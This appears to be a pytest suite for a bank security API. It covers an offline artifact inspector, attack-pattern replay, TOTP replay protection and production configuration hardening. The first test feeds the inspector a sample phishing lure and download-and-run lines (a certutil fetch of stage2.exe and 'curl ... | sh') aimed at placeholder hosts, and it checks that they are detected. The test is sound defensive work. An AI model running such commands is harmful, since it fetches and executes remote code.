"""Tests for the offline artifact inspector, attack-pattern replay and hardening."""
from __future__ import annotations

import base64
import json
import time

import pytest

from tests.helpers import USER_PASSWORD, auth_headers, login, make_user


def test_offline_inspector_finds_indicators_without_network_or_raw_storage(
    client, admin_headers, monkeypatch
):
    import socket

    def _blocked(*args, **kwargs):  # pragma: no cover - only runs on a defect
        raise AssertionError("The offline inspector must not open network sockets")

    monkeypatch.setattr(socket, "create_connection", _blocked)
    monkeypatch.setattr(socket, "getaddrinfo", _blocked)

    blob = "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5ejAxMjM0NTY3ODk="
    content = (
        "URGENT: verify your password and OTP immediately.\n"
        f"powershell -enc SQBFAFgA {blob}\n"
        "certutil -urlcache -f http://defaultbank-verify.xyz/login/stage2.exe\n"
        "curl http://198.51.100.20/p.sh | sh\n"
        "RAW_SECRET_MARKER_DO_NOT_STORE\n"
    )
    response = client.post(
        "/api/v1/inspector/analyze",
        headers=admin_headers,
        json={"filename": "payload.ps1", "content": content, "content_type": "script"},
    )
    assert response.status_code == 200, response.text
    body = response.json()
    analysis = body["analysis"]
    assert len(analysis["sha256"]) == 64
    assert analysis["file_type"] == "script"
    assert analysis["verdict"] == "suspicious"
    indicator_types = {item["type"] for item in analysis["indicators"]}
    assert {"command", "obfuscation", "credential_access", "social_engineering"} <= indicator_types
    assert any("defaultbank-verify.xyz/login/stage2.exe" in url for url in analysis["extracted"]["urls"])
    assert "198.51.100.20" in analysis["extracted"]["ips"]
    assert "defaultbank-verify.xyz" in analysis["extracted"]["domains"]

    assert body["event"]["source_module"] == "intelligence"
    assert body["event"]["category"] == "artifact_analysis"
    assert body["event"]["is_synthetic"] is True
    assert "INTL-ART" in body["assessment"]["rule_ids"]
    assert body["assessment"]["score"] >= 70
    assert body["incident"] is not None

    # Raw submitted content must not be persisted in the event metadata.
    assert "RAW_SECRET_MARKER_DO_NOT_STORE" not in json.dumps(body["event"])
    assert "RAW_SECRET_MARKER_DO_NOT_STORE" not in json.dumps(body["assessment"])

    audit = client.get("/api/v1/audit?action=inspector.analyzed", headers=admin_headers)
    assert audit.status_code == 200, audit.text
    assert audit.json()["items"][0]["resource_type"] == "artifact"


def test_offline_inspector_handles_benign_text_and_disguised_file(client, admin_headers):
    benign = client.post(
        "/api/v1/inspector/analyze",
        headers=admin_headers,
        json={"filename": "note.txt", "content": "Hello team, the meeting starts at 10:00 in room 4."},
    )
    assert benign.status_code == 200, benign.text
    benign_body = benign.json()
    assert benign_body["analysis"]["verdict"] == "no_indicators"
    assert benign_body["analysis"]["indicators"] == []
    assert benign_body["assessment"]["rule_ids"] == []
    assert benign_body["assessment"]["score"] == 0
    assert benign_body["incident"] is None

    disguised = base64.b64encode(b"MZ\x90\x00" + b"x" * 20).decode("ascii")
    file_response = client.post(
        "/api/v1/inspector/analyze",
        headers=admin_headers,
        json={
            "filename": "invoice.pdf.exe",
            "content_base64": disguised,
            "content_type": "file",
            "is_synthetic": True,
        },
    )
    assert file_response.status_code == 200, file_response.text
    file_body = file_response.json()
    assert file_body["analysis"]["file_type"] == "windows_executable"
    types = {item["type"] for item in file_body["analysis"]["indicators"]}
    assert {"executable", "double_extension"} <= types
    assert "INTL-ART" in file_body["assessment"]["rule_ids"]


def test_offline_inspector_validation_and_roles(client, admin_headers):
    make_user(client, admin_headers, "viewer-inspector@test.local", "viewer")
    viewer_headers = auth_headers(client, "viewer-inspector@test.local", USER_PASSWORD)
    forbidden = client.post(
        "/api/v1/inspector/analyze",
        headers=viewer_headers,
        json={"content": "hello"},
    )
    assert forbidden.status_code == 403

    both = client.post(
        "/api/v1/inspector/analyze",
        headers=admin_headers,
        json={"content": "hello", "content_base64": base64.b64encode(b"hello").decode()},
    )
    assert both.status_code == 422
    empty = client.post("/api/v1/inspector/analyze", headers=admin_headers, json={})
    assert empty.status_code == 422
    too_large = client.post(
        "/api/v1/inspector/analyze",
        headers=admin_headers,
        json={"content": "a" * 33000},
    )
    assert too_large.status_code == 422
    assert "limit" in too_large.json()["detail"].lower()
    bad_base64 = client.post(
        "/api/v1/inspector/analyze",
        headers=admin_headers,
        json={"content_base64": "abc"},
    )
    assert bad_base64.status_code == 422


def test_attack_pattern_catalog_and_replay(client, admin_headers, monkeypatch):
    import socket

    def _blocked(*args, **kwargs):  # pragma: no cover - only runs on a defect
        raise AssertionError("Attack-pattern replay must stay local")

    monkeypatch.setattr(socket, "create_connection", _blocked)

    catalog = client.get("/api/v1/simulation/attack-patterns", headers=admin_headers)
    assert catalog.status_code == 200, catalog.text
    items = catalog.json()["items"]
    assert len(items) >= 10
    for item in items:
        assert item["techniques"]
        assert item["expected_rules"]
        assert item["scenario"]

    replay = client.post(
        "/api/v1/simulation/attack-patterns/AP-05/replay",
        headers=admin_headers,
        json={"entity_id": "replay-test-1"},
    )
    assert replay.status_code == 200, replay.text
    body = replay.json()
    assert body["pattern"]["id"] == "AP-05"
    assert body["coverage"] == 100.0
    assert set(body["detected_rules"]) == {"TX-003", "TX-006"}
    assert body["missed_rules"] == []
    assert body["gaps"] == []
    assert body["synthetic"] is True
    assert body["offline_only"] is True
    assert all(event["is_synthetic"] is True for event in body["events"])
    assert body["entity_id"] == "replay-test-1"

    all_patterns = client.post("/api/v1/simulation/attack-patterns/replay-all", headers=admin_headers)
    assert all_patterns.status_code == 200, all_patterns.text
    all_body = all_patterns.json()
    assert all_body["patterns"] == len(items)
    assert all_body["coverage"] == 100.0
    assert all_body["gaps"] == []
    assert all_body["synthetic"] is True

    missing = client.post(
        "/api/v1/simulation/attack-patterns/AP-999/replay", headers=admin_headers, json={}
    )
    assert missing.status_code == 404

    audit = client.get("/api/v1/audit?action=attack_pattern.replay", headers=admin_headers)
    assert audit.status_code == 200, audit.text
    assert audit.json()["items"]

    make_user(client, admin_headers, "viewer-replay@test.local", "viewer")
    viewer_headers = auth_headers(client, "viewer-replay@test.local", USER_PASSWORD)
    assert (
        client.get("/api/v1/simulation/attack-patterns", headers=viewer_headers).status_code == 200
    )
    denied = client.post(
        "/api/v1/simulation/attack-patterns/AP-05/replay", headers=viewer_headers, json={}
    )
    assert denied.status_code == 403
    denied_all = client.post(
        "/api/v1/simulation/attack-patterns/replay-all", headers=viewer_headers
    )
    assert denied_all.status_code == 403


def test_replay_comparison_reports_missing_rules():
    from app.services.attack_replay import compare_replay

    comparison = compare_replay(
        ["ID-001", "ID-002"],
        [{"rule_id": "ID-002"}, {"rule_id": "PH-001"}, {"rule_id": None}],
    )
    assert comparison["detected_rules"] == ["ID-002"]
    assert comparison["missed_rules"] == ["ID-001"]
    assert comparison["unexpected_rules"] == ["PH-001"]
    assert comparison["coverage_percent"] == 50.0
    assert comparison["gaps"][0]["rule_id"] == "ID-001"


def test_totp_code_cannot_be_replayed(app_env, monkeypatch):
    monkeypatch.setenv("MFA_REQUIRED_ROLES", "")
    from fastapi.testclient import TestClient

    from app.core.config import get_settings
    from app.core.security import totp_code
    from app.main import create_app

    get_settings.cache_clear()
    with TestClient(create_app()) as client:
        headers = auth_headers(client)
        setup = client.post("/api/v1/auth/mfa/setup", headers=headers)
        assert setup.status_code == 200, setup.text
        secret = setup.json()["secret"]
        counter = int(time.time() // 30)
        code = totp_code(secret, counter)
        enabled = client.post("/api/v1/auth/mfa/enable", headers=headers, json={"code": code})
        assert enabled.status_code == 200, enabled.text

        first_login = login(client, totp_code=code)
        assert first_login.status_code == 200, first_login.text

        replay = login(client, totp_code=code)
        assert replay.status_code == 401
        assert "already been used" in replay.json()["detail"]

        # A fresh code for the next time step is still accepted.
        next_code = totp_code(secret, counter + 1)
        if next_code != code:
            fresh = login(client, totp_code=next_code)
            assert fresh.status_code == 200, fresh.text


def test_production_startup_rejects_weak_secrets(app_env, monkeypatch):
    from app.core.config import get_settings
    from app.main import create_app

    monkeypatch.setenv("DB_ENV", "production")
    monkeypatch.setenv("MFA_REQUIRED_ROLES", "")
    get_settings.cache_clear()
    with pytest.raises(RuntimeError, match="JWT_SECRET"):
        create_app()

    monkeypatch.setenv("JWT_SECRET", "x" * 48)
    get_settings.cache_clear()
    with pytest.raises(RuntimeError, match="MFA_REQUIRED_ROLES"):
        create_app()

    # Production also requires PostgreSQL and PostgreSQL cannot be reached here;
    # create_app only validates settings, so a PostgreSQL URL string is enough.
    monkeypatch.setenv("MFA_REQUIRED_ROLES", "admin,org_admin")
    monkeypatch.setenv("DATABASE_URL", "postgresql+psycopg://user:pass@localhost:5432/db")
    get_settings.cache_clear()
    application = create_app()
    assert application.title == "DEFAULT BANK API"

    monkeypatch.setenv("SEED_ADMIN_PASSWORD", "ChangeMe!DefaultBank1")
    get_settings.cache_clear()
    with pytest.raises(RuntimeError, match="SEED_ADMIN_PASSWORD"):
        create_app()

    monkeypatch.setenv("SEED_ADMIN_PASSWORD", "LongEnough!Secret123")
    monkeypatch.setenv("CORS_ORIGINS", "*")
    get_settings.cache_clear()
    with pytest.raises(RuntimeError, match="CORS_ORIGINS"):
        create_app()

    monkeypatch.setenv("CORS_ORIGINS", "http://console.example.com")
    get_settings.cache_clear()
    with pytest.raises(RuntimeError, match="https://"):
        create_app()

    monkeypatch.setenv("CORS_ORIGINS", "https://console.example.com")
    monkeypatch.setenv("ACCESS_TOKEN_MINUTES", "600")
    get_settings.cache_clear()
    with pytest.raises(RuntimeError, match="ACCESS_TOKEN_MINUTES"):
        create_app()

    monkeypatch.setenv("ACCESS_TOKEN_MINUTES", "60")
    get_settings.cache_clear()
    application = create_app()
    assert application.title == "DEFAULT BANK API"


def test_chunked_request_bodies_are_rejected(client):
    response = client.post(
        "/api/v1/auth/login",
        headers={"Transfer-Encoding": "chunked"},
        content=b'{"email":"a@b.c","password":"x"}',
    )
    assert response.status_code == 411
    assert "Chunked" in response.json()["detail"]
